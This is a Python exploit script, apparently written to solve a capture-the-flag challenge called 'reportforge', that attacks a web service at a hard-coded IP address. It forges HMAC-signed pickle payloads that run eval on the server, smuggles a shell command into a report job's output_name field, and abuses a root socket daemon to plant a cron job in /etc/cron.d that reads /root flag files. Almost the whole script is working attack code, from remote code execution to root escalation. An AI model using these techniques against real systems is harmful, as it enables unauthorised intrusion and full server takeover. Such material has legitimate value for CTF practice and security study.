#!/usr/bin/env python3
"""Wait for root cron (written via reportd), then collect the flag."""
import subprocess, os, pickle, base64, hmac, hashlib, time, re

B = "http://3.111.13.29:42735"
J = "/tmp/rfF.jar"
KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"
RF = "/mnt/c/Users/Professional/Documents/MultiTool/HomeChats/Chat-94/ctf/reportforge"

def sh(args, out=None):
    cmd = ["curl", "-s", "-m", "60", "-b", J, "-c", J] + args
    if out:
        cmd += ["-o", out, "-w", "%{http_code}"]
    return subprocess.run(cmd, capture_output=True).stdout.decode(errors="replace").strip()

def payload(expr, path):
    class E:
        def __reduce__(self):
            return (eval, (expr,))
    raw = pickle.dumps(E())
    sig = hmac.new(KEY, raw, hashlib.sha256).hexdigest()
    open(path + ".bin", "wb").write((sig + "." + base64.b64encode(raw).decode()).encode())
    return path + ".bin"

if os.path.exists(J):
    os.unlink(J)
sh(["-X", "POST", "-d", "username=zzA&password=zzA", f"{B}/login"], "/tmp/Fl")

# 1) make sure our root cron exists; write it again with correct content (reportd = root write)
PROBE = r'''#!/bin/sh
OUT=/var/spool/reportforge/s3.out
{
echo "== ID"; id
python3 - <<'PY'
import socket
msg = b"1001|WRITE|/etc/cron.d/rfroot|* * * * * root /bin/sh -c 'cat /root/flag /root/flag.txt /root/root.txt 2>/dev/null > /var/spool/reportforge/rootflag.txt; chmod 666 /var/spool/reportforge/rootflag.txt'\n"
s = socket.socket(socket.AF_UNIX); s.settimeout(4); s.connect('/run/reportd.sock'); s.sendall(msg)
print('send =>', s.recv(4096)); s.close()
PY
echo "== CRON"; cat /etc/cron.d/rfroot
} > $OUT 2>&1
chmod 666 $OUT
'''
JOB = "report_id: 1\noutput_name: q; sh /var/spool/reportforge/s3.sh > /var/spool/reportforge/s3.out 2>&1; #\n"
expr = ("{'title':'s3','body':(__import__('builtins').open('/var/spool/reportforge/s3.sh','w').write(%r),"
        "__import__('builtins').open('/var/spool/reportforge/s3.job','w').write(%r),'ok')[2],'tags':''}") % (PROBE, JOB)
print("stage1:", sh(["-X", "POST", "-F", f"backup=@{payload(expr,'/tmp/wF')}", f"{B}/report/import"], "/tmp/Fa"))
print("wait 130s for cron twice")
time.sleep(130)

expr2 = ("{'title':'rootflag','body':(__import__('builtins').open('/var/spool/reportforge/rootflag.txt').read()"
         " if __import__('os').path.exists('/var/spool/reportforge/rootflag.txt') else 'MISSING:'+str(__import__('os').listdir('/var/spool/reportforge'))),'tags':''}")
print("stage2:", sh(["-X", "POST", "-F", f"backup=@{payload(expr2,'/tmp/rF')}", f"{B}/report/import"], "/tmp/Fb"))
sh([f"{B}/"], "/tmp/Fd")
d = open("/tmp/Fd", "rb").read().decode("utf-8", "replace")
ids = re.findall(r'href="/report/(\d+)"[^>]*>\s*rootflag', d)
print("rid:", ids[:3])
if ids:
    sh([f"{B}/report/{ids[0]}"], "/tmp/Fr")
    h = open("/tmp/Fr", "rb").read().decode("utf-8", "replace")
    i = h.find('pre-wrap;">'); j = h.find('</div>', i)
    print("FLAG REPORT BODY:", h[i+11:j][:600])
